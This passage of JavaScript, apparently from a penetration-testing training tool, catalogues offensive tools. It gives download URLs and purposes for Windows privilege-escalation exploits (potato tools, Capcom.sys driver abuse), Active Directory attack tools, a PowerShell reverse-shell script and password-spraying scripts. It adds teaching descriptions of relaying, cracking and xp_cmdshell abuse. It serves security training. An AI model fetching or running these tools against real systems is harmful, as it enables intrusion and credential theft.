      url: 'https://github.com/antonioCoco/JuicyPotatoNG/releases/latest/download/JuicyPotatoNG.zip', extract_member: 'JuicyPotatoNG\\.exe$', dest: 'JuicyPotatoNG.exe', bins: ['JuicyPotatoNG.exe'], source: 'antonioCoco/JuicyPotatoNG', license: 'MIT', purpose: 'Modern DCOM/BITS SeImpersonate -> SYSTEM privilege escalation', av_note: AV },
    { key: 'sigmapotato', label: 'SigmaPotato', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      gh_repo: 'tylerdotrar/SigmaPotato', gh_asset: 'SigmaPotato\\.exe$', dest: 'SigmaPotato.exe', bins: ['SigmaPotato.exe', 'sigmapotato.exe'], source: 'tylerdotrar/SigmaPotato', license: 'MIT', purpose: 'SeImpersonate / RPCSS -> SYSTEM privilege escalation (.NET 4.x)', av_note: AV },
    { key: 'accesschk', label: 'accesschk', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://download.sysinternals.com/files/AccessChk.zip', extract_member: 'accesschk64\\.exe$', dest: 'accesschk64.exe', bins: ['accesschk64.exe', 'accesschk.exe'], source: 'Sysinternals', license: 'Sysinternals EULA', purpose: 'Inspect Windows service, file, and registry DACLs from command line' },
    { key: 'certify', label: 'Certify', category: 'AD', os: 'windows', class: 'stage-win',
      url: 'https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Certify.exe', dest: 'Certify.exe', bins: ['Certify.exe'], source: 'GhostPack/Certify', license: 'BSD-3-Clause', purpose: 'AD CS template enumeration and ESC exploitation from a Windows foothold', av_note: AV },
    { key: 'whisker', label: 'Whisker', category: 'AD', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/Flangvik/SharpCollection/master/NetFramework_4.7_Any/Whisker.exe', dest: 'Whisker.exe', bins: ['Whisker.exe'], source: 'eladshamir/Whisker', license: 'BSD-3-Clause', purpose: 'Shadow Credentials (msDS-KeyCredentialLink) manipulation from Windows', av_note: AV },
    { key: 'krbrelayup', label: 'KrbRelayUp', category: 'AD', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/Flangvik/SharpCollection/master/NetFramework_4.7_Any/KrbRelayUp.exe', dest: 'KrbRelayUp.exe', bins: ['KrbRelayUp.exe'], source: 'Dec0ne/KrbRelayUp', license: 'MIT', purpose: 'Local privilege escalation via Kerberos relaying and Shadow Credentials', av_note: AV },
    { key: 'watson', label: 'Watson', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/Flangvik/SharpCollection/master/NetFramework_4.7_Any/Watson.exe', dest: 'Watson.exe', bins: ['Watson.exe'], source: 'rasta-mouse/Watson', license: 'MIT', purpose: 'Enumerate missing Windows KB patches for local kernel privilege escalation', av_note: AV },
    { key: 'powerup', label: 'PowerUp', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1', dest: 'PowerUp.ps1', bins: ['PowerUp.ps1'], source: 'PowerShellMafia/PowerSploit', license: 'BSD-3-Clause', purpose: 'PowerShell local Windows privilege-escalation checks (Invoke-AllChecks)', av_note: AV },
    { key: 'privesccheck', label: 'PrivescCheck', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://github.com/itm4n/PrivescCheck/releases/latest/download/PrivescCheck.ps1', dest: 'PrivescCheck.ps1', bins: ['PrivescCheck.ps1'], source: 'itm4n/PrivescCheck', license: 'MIT', purpose: 'Comprehensive PowerShell Windows privilege-escalation enumerator', av_note: AV },
    { key: 'domainpasswordspray', label: 'DomainPasswordSpray', category: 'AD', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/dafthack/DomainPasswordSpray/master/DomainPasswordSpray.ps1', dest: 'DomainPasswordSpray.ps1', bins: ['DomainPasswordSpray.ps1'], source: 'dafthack/DomainPasswordSpray', license: 'MIT', purpose: 'Lockout-aware Active Directory password spraying from a Windows foothold', av_note: AV },
    { key: 'sharpgpoabuse', label: 'SharpGPOAbuse', category: 'AD', os: 'windows', class: 'stage-win', url: 'https://raw.githubusercontent.com/Flangvik/SharpCollection/master/NetFramework_4.7_Any/SharpGPOAbuse.exe', dest: 'SharpGPOAbuse.exe', bins: ['SharpGPOAbuse.exe'], source: 'FSecureLABS/SharpGPOAbuse', license: 'GPL-3.0', purpose: 'Abuse writable Active Directory Group Policy Objects from a Windows foothold', av_note: AV },
    { key: 'invoke-powershelltcp', label: 'Invoke-PowerShellTcp', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/samratashok/nishang/master/Shells/Invoke-PowerShellTcp.ps1', dest: 'Invoke-PowerShellTcp.ps1', bins: ['Invoke-PowerShellTcp.ps1', 'rev.ps1'], source: 'samratashok/nishang', license: 'GPL-3.0', purpose: 'Nishang PowerShell interactive reverse shell script (stager / rev.ps1)', av_note: AV },
    { key: 'azure-adconnect', label: 'Azure-ADConnect', category: 'AD', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/Hackplayers/PsCabesha-tools/master/Privesc/Azure-ADConnect.ps1', dest: 'Azure-ADConnect.ps1', bins: ['Azure-ADConnect.ps1', 'Azure-AD-Connect.ps1', 'Get-MSOLCredentials.ps1'], source: 'Hackplayers/PsCabesha-tools', license: 'GPL-3.0', purpose: 'Extract and decrypt MSOL sync credentials from local Entra / Azure AD Connect ADSync DB', av_note: AV },
    { key: 'eoploaddriver', label: 'EoPLoadDriver', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      build: 'mingw-eoploaddriver', dest: 'EoPLoadDriver.exe', bins: ['EoPLoadDriver.exe', 'eoploaddriver.exe', 'eoploaddriver'], source: 'Tarlogic / MinGW cross-build', license: 'MIT', purpose: 'Loads a kernel driver via SeLoadDriverPrivilege (auto-compiled with mingw-w64 into www/)', av_note: AV },
    { key: 'exploitcapcom', label: 'ExploitCapcom', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      build: 'mingw-exploitcapcom', dest: 'ExploitCapcom.exe', bins: ['ExploitCapcom.exe', 'exploitcapcom.exe', 'exploitcapcom'], source: 'tandasat/ExploitCapcom / MinGW cross-build', license: 'MIT', purpose: 'Triggers SYSTEM token elevation via loaded Capcom.sys IOCTL with CLI command support (auto-compiled with mingw-w64)', av_note: AV },
    { key: 'capcom.sys', label: 'Capcom.sys', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://github.com/magicsword-io/LOLDrivers/raw/main/drivers/73c98438ac64a68e88b7b0afd11ba140.bin', sha256: 'da6ca1fb539f825ca0f012ed6976baf57ef9c70143b7a1e88b4650bf7a925e24', dest: 'Capcom.sys', bins: ['Capcom.sys', 'capcom.sys'], source: 'LOLDrivers (magicsword-io) pinned SHA-256', license: 'proprietary', purpose: 'Signed vulnerable kernel driver paired with SeLoadDriverPrivilege + ExploitCapcom', av_note: AV },
    { key: 'semanagevolumeexploit', label: 'SeManageVolumeExploit', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      gh_repo: 'CsEnox/SeManageVolumeExploit', gh_asset: 'SeManageVolumeExploit.*\\.(zip|exe)$', extract_member: 'SeManageVolumeExploit\\.exe$', dest: 'SeManageVolumeExploit.exe', bins: ['SeManageVolumeExploit.exe', 'semanagevolumeexploit.exe', 'semanagevolumeexploit'], source: 'CsEnox/SeManageVolumeExploit', license: 'MIT', purpose: 'Grants full read/write permissions across the system volume via SeManageVolumePrivilege', av_note: AV },
    { key: 'tzres.dll', label: 'tzres.dll', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      build: 'mingw-tzres-dll', dest: 'tzres.dll', bins: ['tzres.dll'], source: 'mingw-w64 generic command-runner DLL', license: 'MIT', purpose: 'Generic x64 runner DLL (executes C:\\Windows\\Temp\\tzres.cmd once under SYSTEM via SeManageVolume / SeRestore)', av_note: AV },
  ];
  MAT.forEach(function (e) {
    if (e.on_kali === undefined) e.on_kali = false;
    if (!e.canonical) e.canonical = (e.bins && e.bins[0]) || e.key;
    if (!e.variants) e.variants = (e.bins && e.bins.slice()) || [e.key];
    e.version = e.version || 'latest';
    e.sha256 = e.sha256 || '';
    A[e.key] = e;
  });

  // Staged tool aliases
  A['oledump.py'] = A.oledump;
  A.PrintSpoofer = A.printspoofer;
  A.Rubeus = A.rubeus;
  A['Rubeus.exe'] = A.rubeus;
  A['jdwp_shellifier.py'] = A['jdwp-shellifier'];
  A['jdwp-shellifier.py'] = A['jdwp-shellifier'];
  A.JuicyPotatoNG = A.juicypotatong;
  A.SigmaPotato = A.sigmapotato;
  A['default-jdk-headless'] = A.jdb;
  A.openjdk = A.jdb;
  A.Watson = A.watson;
  A['les.sh'] = A['linux-exploit-suggester'];
  A.les = A['linux-exploit-suggester'];

  // ligolo-agent / ligolo-proxy aliases some moves reference -> fold onto ligolo-ng
  ['ligolo-agent', 'ligolo-proxy'].forEach(function (n) { if (!A[n]) A[n] = A['ligolo-ng']; });

  // -- 4. Shells + OS-native binaries - nothing to install/stage; present by definition.
  ['bash', 'sh', 'cmd', 'powershell', 'pwsh', 'stty', 'script', 'sudo', 'su', 'wmic', 'sc', 'reg',
   'icacls', 'certutil', 'msiexec', 'lxc',
   'cat', 'grep', 'find', 'ln', 'tar', 'unzip', 'strings', 'uname', 'ip', 'systemctl',
   'busctl', 'sudoedit', 'screen', 'tmux', 'git', 'python', 'python2', 'debugfs', 'ruby', 'gpg', 'docker',
   'kubectl', 'aws', 'az', 'gcloud', 'wsl', 'net', 'schtasks', 'type', 'diskshadow',
   'fodhelper', 'procmon', 'sqlplus', 'burp', 'graphql', 'barmie', 'quiche-client',
   'ifconfig', 'ipconfig', 'netstat', 'route', 'arp', 'unshadow', 'runas', 'robocopy',
   'doas', 'ansible-playbook', 'borg', 'restic', 'composer', 'objdump', 'strace', 'nm', 'readelf'].forEach(function (n) {
    if (!A[n]) A[n] = { key: n, label: n, category: 'Built-in', os: 'multi', class: 'builtin',
      on_kali: true, install: '', canonical: n, variants: [n], source: '', license: '', purpose: 'shell / OS-native binary' };
  });

  // a few remaining referenced tools
  A.psexec = A.psexec || A['impacket-psexec'];                 // bare `psexec` -> impacket
  A.secretsdump = A.secretsdump || A['impacket-secretsdump'];
  A.mssqlclient = A.mssqlclient || A['impacket-mssqlclient'];
  A.smbexec = A.smbexec || A['impacket-smbexec'];
  A.wmiexec = A.wmiexec || A['impacket-wmiexec'];
  A.dcomexec = A.dcomexec || A['impacket-dcomexec'];
  A['owneredit.py'] = A['owneredit.py'] || A['impacket-owneredit'];
  A.ilspycmd = A.ilspycmd || A['mono-utils'];
  A.impacket = A.impacket || A['impacket-secretsdump'];
  A.msfconsole = A.msfconsole || A.metasploit;
  A.xfreerdp3 = A.xfreerdp3 || A.xfreerdp;
  // Debian dropped the standalone `ntpdate` package; the command now ships in `ntpsec-ntpdate`. Install-if-missing.
  A.ntpdate = A.ntpdate || { key: 'ntpdate', label: 'ntpdate', category: 'Support', os: 'linux', class: 'apt',
    on_kali: false, install: 'sudo apt install -y ntpsec-ntpdate', bins: ['ntpdate'], canonical: 'ntpdate', variants: ['ntpdate'], source: 'kali/ntpsec-ntpdate', license: '', purpose: 'clock sync before Kerberos (KRB_AP_ERR_SKEW)' };
  A['autoblue-ms17-010'] = A['autoblue-ms17-010'] || { key: 'autoblue-ms17-010', label: 'AutoBlue-MS17-010', category: 'Exploitation', os: 'linux', class: 'git', on_kali: false,
    install: 'git clone https://github.com/3ndG4me/AutoBlue-MS17-010 ~/tools/AutoBlue-MS17-010', canonical: 'eternalblue_exploit7.py', variants: ['eternalblue_exploit7.py', 'eternalblue_exploit8.py', 'zzz_exploit.py', 'autoblue-ms17-010', 'autoblue'], source: '3ndG4me/AutoBlue-MS17-010', license: 'see upstream', purpose: 'EternalBlue (MS17-010) exploit chain' };
  // the Zerologon exploit restore helpers live in the same SecuraBV repo as the tester
  ['set_empty_pw.py', 'reinstall_original_pw.py'].forEach(function (n) { if (!A[n]) A[n] = A['zerologon-scan']; });

  // One-line "what it is / what it's for" blurbs for the Loadout hover cards - the base Kali tools ship with
  // no purpose text, so the catalog can't teach without them. Proper sentence capitalization; kept terse.
  var PURPOSE = {
    nmap: 'Port + service scanner, the backbone of every box\'s recon.',
    masscan: 'Mass-rate port scanner for sweeping large ranges fast.',
    rustscan: 'Fast port sweep that auto-feeds its results into Nmap.',
    dig: 'DNS lookups, records, zone transfers, reverse sweeps.',
    nslookup: 'Quick interactive DNS queries (A / MX / NS checks).',
    dnsenum: 'DNS enumeration, subdomains, zone transfers, brute.',
    dnsrecon: 'DNS recon, records, AXFR, and subdomain brute-forcing.',
    onesixtyone: 'Fast SNMP community-string scanner.',
    snmpwalk: 'Walk SNMP OIDs to pull config, users, and routes.',
    'snmp-check': 'Human-readable SNMP enumeration of a single host.',
    'smtp-user-enum': 'Enumerate valid users via SMTP VRFY / EXPN / RCPT.',
    swaks: 'Swiss-army SMTP client for testing and sending mail.',
    'ike-scan': 'Fingerprint and enumerate IKE / IPsec VPN endpoints.',
    finger: 'Query the legacy finger service for user info.',
    ftp: 'Interactive FTP client, anonymous access and file pulls.',
    ldapsearch: 'Raw LDAP queries against a domain controller.',
    windapsearch: 'Enumerate AD users, groups, and computers over LDAP.',
    kerbrute: 'Fast Kerberos user enumeration and password spraying.',
    smbclient: 'Interactive SMB client, list and grab file shares.',
    smbmap: 'Enumerate SMB shares and permissions across hosts.',
    rpcclient: 'MS-RPC client, users, groups, and policy over SMB.',
    enum4linux: 'Classic SMB / Samba enumeration wrapper.',
    'enum4linux-ng': 'Rewritten enum4linux with JSON / YAML output.',
    nxc: 'NetExec, swiss-army SMB / LDAP / WinRM / MSSQL abuse.',
    nltest: 'Windows domain-trust and DC discovery (runs on target).',
    kinit: 'Request a Kerberos TGT into your ccache (for PtT).',
    klist: 'List the Kerberos tickets cached in your ccache.',
    responder: 'Poison LLMNR / NBT-NS / mDNS to capture net-NTLM hashes.',
    ntlmrelayx: 'Relay captured NTLM auth to SMB / LDAP / HTTP targets.',
    mitm6: 'Spoof DHCPv6 / DNS to coerce Windows auth for relaying.',
    hashcat: 'GPU password cracker, the heavy hitter.',
    john: 'John the Ripper, CPU cracker and the *2john helpers.',
    hashid: 'Identify a hash type from its format.',
    'name-that-hash': 'Identify hash types (a modern hashid alternative).',
    'gpp-decrypt': 'Decrypt the fixed-key cpassword from GPP XML.',
    'psk-crack': 'Crack IKE aggressive-mode PSK hashes.',
    '7z2john': 'Extract a crackable hash from a 7-Zip archive.',
    rar2john: 'Extract a crackable hash from a RAR archive.',
    zip2john: 'Extract a crackable hash from a ZIP archive.',
    fcrackzip: 'Test dictionary wordlists directly against legacy ZipCrypto ZIP archives.',
    ssh2john: 'Extract a crackable hash from an encrypted SSH private key.',
    keepass2john: 'Extract a crackable hash from a KeePass .kdbx database.',
    gpg2john: 'Extract a crackable hash from an encrypted GPG private key.',
    hydra: 'Online brute-force across dozens of login protocols.',
    ffuf: 'Fast web fuzzer, directories, vhosts, parameters.',
    feroxbuster: 'Recursive web content / directory discovery.',
    gobuster: 'Directory, DNS, and vhost brute-forcing.',
    wfuzz: 'Web fuzzer for parameters, dirs, and injection points.',
    nikto: 'Web-server vulnerability and misconfiguration scanner.',
    wpscan: 'WordPress enumeration and vulnerability scanner.',
    whatweb: 'Fingerprint web tech stacks and CMS versions.',
    sqlmap: 'Automated SQL-injection detection and exploitation.',
    arjun: 'Discover hidden HTTP parameters on an endpoint.',
    wget: 'Fetch files and pages over HTTP(S) / FTP.',
    curl: 'Scriptable HTTP(S) client, the web multitool.',
    nc: 'Netcat, raw TCP / UDP connections and listeners.',
    ncat: 'Nmap\'s netcat, adds TLS, proxies, better listeners.',
    openssl: 'TLS toolkit, connect, inspect certs, generate keys.',
    mount: 'Mount remote / local filesystems (NFS, SMB, etc.).',
    showmount: 'List the NFS exports a host offers.',
    python3: 'Scripting plus a quick HTTP server for file transfer.',
    java: 'Runtime for .jar tooling (ysoserial, BloodHound CE).',
    svn: 'Subversion client, dump source from exposed repos.',
    rlwrap: 'Add readline (history, arrows) to a raw shell.',
    ssh: 'Secure shell client, access, tunnels, port-forwards.',
    sshpass: 'Supply an SSH password non-interactively in scripts.',
    xfreerdp: 'RDP client, pass creds or hashes to Windows.',
    vncviewer: 'VNC client for exposed or weak VNC services.',
    'evil-winrm': 'The go-to WinRM shell (creds, hashes, scripts).',
    proxychains: 'Force a tool through a SOCKS / HTTP proxy chain.',
    proxychains4: 'Proxychains-ng, pivot tools over a SOCKS proxy.',
    sshuttle: 'VPN-like pivot tunnelled over a plain SSH session.',
    mysql: 'MySQL client, query and abuse exposed databases.',
    mariadb: 'MariaDB client (MySQL-compatible).',
    psql: 'PostgreSQL client, query and command-exec paths.',
    'redis-cli': 'Redis client, read keys, write webshells or SSH keys.',
    'mssqlclient.py': 'Impacket MSSQL client, query and xp_cmdshell.',
    'impacket-mssqlclient': 'Impacket MSSQL client, query and xp_cmdshell.',
    'bloodhound-python': 'Collect BloodHound data remotely from Linux.',
    sprayhound: 'Password-spray AD and mark owned in BloodHound.',
    metasploit: 'The Metasploit console, exploits and post modules.',
    msfvenom: 'Generate payloads and shellcode in any format.',
    'git-dumper': 'Reconstruct source from an exposed .git directory.',
  };
  Object.keys(PURPOSE).forEach(function (k) { if (A[k] && !(A[k].purpose || '').trim()) A[k].purpose = PURPOSE[k]; });

  // Fuller "what it is / what you use it for" descriptions for the Loadout hover cards - written to teach a
  // newcomer, not just label the tool. (`purpose` stays the short chip/catalog label.) Educational; proper caps.
  var DESC = {
    nmap: 'The go-to network scanner. Run it first on any target to discover open ports and fingerprint the services and versions behind them, the map that tells you where to attack.',
    masscan: 'An Internet-scale port scanner built for raw speed. Use it to sweep huge IP ranges or all 65,535 ports far faster than Nmap, then follow up with Nmap on whatever it finds.',
    rustscan: 'A very fast port scanner that finds open ports in seconds and hands them straight to Nmap for service detection, masscan’s speed with Nmap’s depth.',
    dig: 'A DNS query tool. Look up a domain’s records (A, MX, NS, TXT) and attempt zone transfers (AXFR), which can dump every record a misconfigured DNS server knows.',
    nslookup: 'A simple DNS lookup client. Quickly resolve names to IPs and check A/MX/NS records against a specific DNS server.',
    dnsenum: 'A DNS enumeration tool. Pulls records, tries zone transfers, and brute-forces subdomains to map out a target’s DNS footprint.',
    dnsrecon: 'A DNS reconnaissance tool. Enumerates records, attempts AXFR zone transfers, and brute-forces hostnames to surface servers you didn’t know existed.',
    onesixtyone: 'A fast SNMP scanner. Sprays a list of community strings (like “public”) at hosts to find devices with SNMP exposed and guessable.',
    snmpwalk: 'Queries a device over SNMP and walks its data tree (OIDs), which can leak running processes, user accounts, network routes, and installed software.',
    'snmp-check': 'A friendlier SNMP enumerator that formats everything a host exposes over SNMP into readable sections, users, processes, shares, and more.',
    'smtp-user-enum': 'Probes a mail server with VRFY/EXPN/RCPT to confirm which usernames exist, a quick way to build a valid user list for password attacks.',
    swaks: 'A flexible SMTP test client. Use it to talk to a mail server, test for open relays, and craft or send emails.',
    'ike-scan': 'Fingerprints and enumerates IPsec VPN gateways over IKE, revealing the VPN in use and sometimes an aggressive-mode handshake you can crack offline.',
    finger: 'A client for the legacy finger service. Where it’s exposed it reveals usernames and login details, old, but still seen on exam and CTF boxes.',
    ftp: 'A command-line FTP client. Connect to FTP servers (often with anonymous login) to browse and pull files that may hold creds or source code.',
    ldapsearch: 'Queries a domain controller’s LDAP directory directly. With valid or anonymous bind you can dump users, groups, and attributes across the whole domain.',
    windapsearch: 'Automates the common Active Directory LDAP queries (list all users, groups, computers, and admins) so you don’t hand-craft ldapsearch filters.',
    kerbrute: 'Tests Kerberos pre-authentication to enumerate valid domain usernames and to password-spray, fast and quiet, since it avoids normal logon logging.',
    smbclient: 'An interactive SMB/Windows file-share client. List shares on a host and download files from them, including with anonymous or guest access.',
    smbmap: 'Enumerates SMB shares across hosts and shows exactly which ones you can read or write, the fast way to find loot on Windows networks.',
    rpcclient: 'Talks to Windows over MS-RPC. With a null or authenticated session you can enumerate users, groups, and password policy from a domain or server.',
    enum4linux: 'A classic all-in-one wrapper that runs many SMB/Samba checks (users, shares, groups, policy) against a Windows or Samba host in one shot.',
    'enum4linux-ng': 'A modern rewrite of enum4linux with cleaner output and JSON/YAML export. Same job: enumerate everything SMB will give up about a host.',
    nxc: 'NetExec (formerly CrackMapExec), the Swiss-army knife for Windows networks. Validate and spray creds across SMB/WinRM/LDAP/MSSQL, dump hashes, and enumerate shares.',
    nltest: 'A built-in Windows command (run on the target) for discovering domain controllers and mapping domain trust relationships during AD enumeration.',
    kinit: 'Requests a Kerberos ticket (TGT) from a password, hash, or keytab and stores it in your ticket cache, the setup step for pass-the-ticket.',
    klist: 'Lists the Kerberos tickets in your cache so you can confirm which TGT/TGS you hold before using them against services.',
    responder: 'Answers Windows name-resolution requests (LLMNR/NBT-NS/mDNS) on the local network to make machines authenticate to you, capturing their NetNTLM hashes for cracking or relaying.',
    ntlmrelayx: 'Takes NTLM authentication you’ve captured or coerced and relays it to machines you lack creds for, a core way to move laterally without cracking a password.',
    mitm6: 'Abuses Windows’ preference for IPv6 by acting as a rogue DHCPv6/DNS server, funnelling victim authentication to you so it can be relayed (usually with ntlmrelayx).',
    hashcat: 'A GPU-accelerated password cracker. Feed it captured hashes and a wordlist (plus rules or masks) and it recovers plaintext passwords offline, the fastest way to crack at scale.',
    john: 'John the Ripper, a versatile CPU password cracker. Handles many hash formats and ships the *2john helpers that pull crackable hashes out of files and archives.',
    hashid: 'Identifies what kind of hash you’re looking at from its format, so you know which hashcat/John mode to use before cracking.',
    'name-that-hash': 'A modern hash identifier, paste a hash and it names the likely algorithm and the matching hashcat mode.',
    'gpp-decrypt': 'Decrypts passwords Windows stored in Group Policy Preferences. Microsoft published the key, so any cpassword found in SYSVOL is instantly recoverable.',
    'psk-crack': 'Cracks the pre-shared key from an IPsec VPN aggressive-mode handshake captured with ike-scan, turning a VPN into a foothold.',
    '7z2john': 'Extracts a crackable hash from a password-protected 7-Zip archive so John or hashcat can recover the password.',
    rar2john: 'Extracts a crackable hash from a password-protected RAR archive for offline cracking.',
    zip2john: 'Extracts a crackable hash from a password-protected ZIP archive so you can crack it offline.',
    hydra: 'An online brute-force and password-spray tool. Throws username/password guesses at live services (SSH, RDP, HTTP forms, FTP, and dozens more) to find valid logins.',
    ffuf: 'A fast web fuzzer. Put a FUZZ keyword in a URL to brute-force directories, files, virtual hosts, or parameters and uncover hidden parts of a web app.',
    feroxbuster: 'A fast, recursive content-discovery tool. Point it at a site and it brute-forces directories and files, automatically diving into the ones it finds.',
    gobuster: 'Brute-forces hidden web content, DNS subdomains, or virtual hosts from a wordlist, a staple for finding pages and vhosts an app doesn’t link to.',
    wfuzz: 'A web fuzzer for brute-forcing anything in a request (directories, parameters, headers, values) useful for locating injection points and hidden inputs.',
    nikto: 'A web-server scanner that checks for thousands of known dangerous files, outdated software, and common misconfigurations to flag quick wins.',
    wpscan: 'A WordPress scanner. Enumerates users, themes, and plugins and flags known vulnerabilities, the first thing to run against any WordPress site.',
    whatweb: 'Fingerprints a website: web server, frameworks, CMS, and their versions, so you know what you’re dealing with before choosing an attack.',
    sqlmap: 'Automates finding and exploiting SQL injection, detects injectable parameters, dumps databases, and can even run commands on the database server.',
    arjun: 'Discovers hidden HTTP parameters an endpoint accepts but doesn’t advertise, often the way into injection, IDOR, or debug functionality.',
    wget: 'A command-line downloader. Pull files or whole pages over HTTP(S)/FTP, commonly used to grab tools onto a target or mirror a site.',
    curl: 'The universal command-line HTTP client. Craft any request, inspect headers and responses, hit APIs, and script web interactions, essential for manual web testing.',
    nc: 'Netcat, the TCP/IP Swiss-army knife. Open raw connections, set up listeners to catch reverse shells, and move data between machines.',
    ncat: 'Nmap’s modern netcat. Same raw connections and listeners as nc, plus TLS, proxies, and access control, a sturdier shell catcher.',
    openssl: 'A full TLS toolkit. Connect to and inspect HTTPS services, read certificates for hostnames and hidden domains, and generate keys and certs.',
    mount: 'Attaches a remote or local filesystem to your machine, commonly used to mount an exposed NFS or SMB export and browse its files directly.',
    showmount: 'Lists the NFS exports a server offers and who may mount them, the recon step before mounting a network file share.',
    python3: 'The scripting workhorse. Run exploit scripts, and spin up an instant web server (python3 -m http.server) to transfer files to and from targets.',
    java: 'The Java runtime, needed to run .jar tooling such as ysoserial (deserialization payloads) and the BloodHound GUI.',
    svn: 'A Subversion client. Where a repo is exposed, check it out to recover source code, and its history, which often holds removed secrets.',
    rlwrap: 'Wraps a program to add readline features. Run your netcat listener through it for command history and arrow-key editing in otherwise raw reverse shells.',
    ssh: 'The secure shell client. Log into Linux hosts, and build tunnels and port-forwards to pivot through a compromised machine into networks behind it.',
    sshpass: 'Supplies an SSH password non-interactively so you can script logins or spray credentials without being prompted each time.',
    xfreerdp: 'A Remote Desktop (RDP) client for Windows. Log in with a password or, via pass-the-hash, with an NTLM hash.',
    vncviewer: 'A VNC client for graphical remote-control services, useful against exposed or weakly/zero-authenticated VNC servers.',
    'evil-winrm': 'The go-to interactive shell over Windows Remote Management (WinRM/5985). Log in with a password or hash for a feature-rich PowerShell session with upload/download built in.',
    proxychains: 'Forces a command-line tool to route its traffic through a proxy (usually a SOCKS proxy from your pivot), so you can reach internal hosts with your normal tools.',
    proxychains4: 'The current proxychains. Same job: tunnel tools like Nmap or NetExec through a SOCKS proxy to attack networks behind a compromised host.',
    sshuttle: 'Turns a plain SSH login into a lightweight VPN, routing whole subnets through the pivot so your tools reach internal hosts with no per-tool proxy setup.',
    mysql: 'The MySQL command-line client. Connect to a MySQL server to read data and, with the right privileges, read/write files or run commands on the host.',
    mariadb: 'The MariaDB client (a drop-in MySQL replacement). Same use: query exposed databases and look for file read/write or command-exec paths.',
    psql: 'The PostgreSQL client. Connect to a Postgres server to query data and, with enough privileges, reach file access or command execution.',
    'redis-cli': 'The Redis client. Connect to an exposed Redis instance to read its data and abuse it to write files (webshells, SSH keys, cron jobs) for code execution.',
    'mssqlclient.py': 'Impacket’s MSSQL client. Log in with domain or SQL creds to query databases and enable xp_cmdshell to run OS commands on the server.',
    'impacket-mssqlclient': 'Impacket’s MSSQL client. Authenticate to SQL Server and, with privileges, turn on xp_cmdshell to execute OS commands on the host.',
    'bloodhound-python': 'Collects Active Directory data (users, groups, sessions, ACLs) remotely from Linux and outputs it for BloodHound, which maps attack paths to Domain Admin.',
    sprayhound: 'Password-sprays AD accounts safely (respecting lockout policy) and marks any it compromises as owned in BloodHound.',
    metasploit: 'The Metasploit Framework console, a huge library of exploits, payloads, and post-exploitation modules in one tool. (OSCP limits its use to a single target.)',
    msfvenom: 'Generates payloads and shellcode in any format (exe, elf, raw, and more), most often used to build a reverse shell to deliver to a target.',
    'git-dumper': 'Reconstructs a web app’s source code from an exposed .git directory, which frequently contains hard-coded credentials and secrets in its history.',
    certipy: 'The AD Certificate Services attack tool. Finds and exploits vulnerable certificate templates (ESC1-ESC8) to obtain certs that authenticate as privileged users.',
    bloodyad: 'Reads and abuses Active Directory objects over LDAP, enumerate what you can write to, then flip attributes or ACLs to escalate privileges.',
    coercer: 'Forces a Windows host (often a DC) to authenticate to you across many RPC methods, the trigger half of coerce-and-relay attacks like PetitPotam.',
    pywhisker: 'Adds “shadow credentials” (a key you control) to an account you can write to, letting you authenticate as it via certificates, a stealthy takeover.',
    targetedkerberoast: 'Temporarily sets an SPN on accounts you can write to, Kerberoasts them for a crackable hash, then cleans up, Kerberoasting without a pre-existing SPN.',
    sccmhunter: 'Enumerates and attacks Microsoft SCCM/MECM, which often holds network-access-account credentials and offers paths to mass code execution.',
    pygpoabuse: 'Abuses write access to a Group Policy Object to push a scheduled task to every machine it applies to, a fast route to code execution or privilege escalation.',
    'zerologon-scan': 'Safely checks whether a domain controller is vulnerable to Zerologon (CVE-2020-1472), a flaw that can reset the DC machine account and hand over the domain.',
    'petitpotam.py': 'Coerces a Windows host (classically a DC) to authenticate to you via EFSRPC (PetitPotam), the trigger for relaying to AD CS or another host.',
    'printerbug.py': 'Uses the MS-RPRN “printer bug” to coerce a target into authenticating to you, another trigger for coerce-and-relay lateral movement.',
    'dfscoerce.py': 'Coerces authentication from a Windows host via the MS-DFSNM interface, a coercion trigger that often works when PetitPotam is patched.',
    'nopac.py': 'Exploits the noPac / sAMAccountName-spoofing flaws (CVE-2021-42278/42287) to escalate from a normal domain user to Domain Admin on unpatched DCs.',
    'cve-2021-1675.py': 'Exploits PrintNightmare (CVE-2021-1675/34527) in the Windows Print Spooler to run code as SYSTEM, locally or remotely.',
    linpeas: 'Runs a huge battery of Linux privilege-escalation checks and highlights the promising findings (sudo rights, SUID binaries, creds, misconfigs) in color.',
    linenum: 'A lighter Linux local-enumeration script that gathers system, user, and config details to help you spot privilege-escalation openings.',
    'linux-exploit-suggester': 'Compares a Linux host’s kernel and packages against known exploits and suggests which public privilege-escalation exploits are likely to work.',
    pspy: 'Watches processes and scheduled tasks on Linux in real time without root, great for catching cron jobs and commands that run as other users.',
    socat: 'A more capable netcat. Build encrypted shells, relays, and port-forwards, and upgrade a basic reverse shell into a stable interactive (TTY) one.',
    winpeas: 'The Windows counterpart to linPEAS. Enumerates the host for privilege-escalation paths, weak service configs, stored creds, tokens, and more.',
    'winpeas-any': 'Architecture-independent .NET build of winPEAS (winPEASany.exe) that runs across both x64 and x86 Windows hosts.',
    'winpeas-bat': 'A .bat build of winPEAS for constrained Windows shells where the .exe won’t run, same privilege-escalation enumeration.',
    seatbelt: 'A C# host-survey tool that collects dozens of security-relevant details from a Windows machine (creds, tokens, configs) to find privesc and lateral-movement leads.',
    powerview: 'A PowerShell toolkit for Active Directory recon, enumerate users, groups, ACLs, trusts, and sessions directly from a compromised Windows host.',
